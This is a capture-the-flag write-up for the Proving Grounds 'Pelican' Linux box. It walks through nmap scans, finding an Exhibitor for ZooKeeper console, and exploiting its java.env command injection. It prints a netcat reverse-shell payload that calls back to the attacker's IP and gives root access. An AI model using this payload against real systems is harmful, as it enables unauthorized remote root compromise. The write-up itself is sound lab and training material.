---
title: "Pelican - Writeup"
linkTitle: "Pelican"
weight: 8
featured: true
platform: "PG"
name: "Pelican"
os: "Linux"
difficulty: "Medium"
release: "N/A"
ip: "192.168.109.98"
# Drop a real avatar at static/img/pg/pelican.png and uncomment:
# avatar: "/img/pg/pelican.png"
tags: ["linux", "zookeeper", "exhibitor", "edb-48654", "command-injection", "root-shell"]
description: "Linux box running Exhibitor for ZooKeeper. A command injection vulnerability in Exhibitor's Config editor (the java.env script field) delivers a reverse shell that lands with root privileges."
---

{{< htb name="Pelican" os="Linux" difficulty="Medium" ip="192.168.109.98" platform="PG" >}}

## Reconnaissance

```
(root㉿kali)# nmap 192.168.109.98 -p22,445,631,2181,2222,8080,46295 -sCV
```
```
PORT      STATE SERVICE     VERSION
22/tcp    open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
445/tcp   open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
631/tcp   open  ipp         CUPS 2.2
2181/tcp  open  zookeeper   Zookeeper 3.4.6-1569965 (Built on 02/20/2014)
2222/tcp  open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
8080/tcp  open  http        Jetty 1.0
|_http-title: Error 404 Not Found
46295/tcp open  java-rmi    Java RMI
Service Info: Host: PELICAN; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```
```
| smb-os-discovery: 
|   OS: Windows 6.1 (Samba 4.9.5-Debian)
|   Computer name: pelican
|   NetBIOS computer name: PELICAN\x00
|   FQDN: pelican
```

Port 2181 confirms a ZooKeeper instance, and the Jetty server on 8080 is a strong hint that **Exhibitor for ZooKeeper**, a web-based ZooKeeper management console, is sitting in front of it. Browsing to `http://192.168.109.98:8080/exhibitor/v1/ui/index.html` confirms it, landing on the Exhibitor Config tab.

## Enumeration

Exhibitor web UI versions 1.0.9 through 1.7.1 are affected by a command injection vulnerability in the Config editor (EDB-48654). With Editing flipped to ON, any value saved into the **java.env script** field is later evaluated as a shell environment script, so wrapping a command in `$()` gets it executed on the host.

Flipping Editing to ON and entering a reverse shell payload into the java.env script field:

```bash
$(/bin/nc -e /bin/sh 192.168.45.187 80 &)
```

![Exhibitor for ZooKeeper Config tab with the command-injection payload entered into the java.env script field](/img/pg/pelican/01-exhibitor-config-java-env-payload.png)

## Initial Foothold

With the listener up, committing the config (Commit... > All At Once) triggers Exhibitor to write out `java.env` and restart the ZooKeeper process, executing the injected command along the way.

```
(root㉿kali)# nc -lnvp 80
```
```
listening on [any] 80 ...
connect to [192.168.45.187] from (UNKNOWN) [192.168.109.98] 42338
```

The shell drops straight into the ZooKeeper install directory, and it's already running with root privileges, no further privilege escalation is needed.

```bash
ls
```
```
bin
build.xml
CHANGES.txt
conf
...
zookeeper-3.4.6.jar
zookeeper.out
```

```bash
cd /root
pwd
cat /root/proof.txt
```
```
/
251fc1e6d8f7d212462e012c3c3b97ee
```

## Privilege Escalation

None required: the reverse shell spawned by the injected command inherits the privileges of the process that runs Exhibitor/ZooKeeper on this host, which is root. There's no separate escalation chain to walk through.

```bash
cd /home/charles
ls
cat local.txt
```
```
local.txt
251fc1e6d8f7d212462e012c3c3b97ee
```

## Lessons learned

- A management UI exposed on a non-standard-looking port (8080, 8081) is worth browsing directly, Exhibitor for ZooKeeper doesn't announce itself in a banner grab and only shows up once the page is actually opened.
- Config editors that let an app write out its own startup/environment scripts are a classic injection surface: anything that gets persisted to disk and then sourced or executed by the application is effectively a command execution primitive once write access is obtained.
- Checking `id` or `whoami` immediately after landing a shell saves time, here the service itself was already running as root, so there was no privilege escalation path to hunt for.
- Older, unmaintained ZooKeeper management tooling (Exhibitor's last release predates this CVE's disclosure) is still found running in the wild and is worth fingerprinting specifically, not just treating as "some Jetty app."
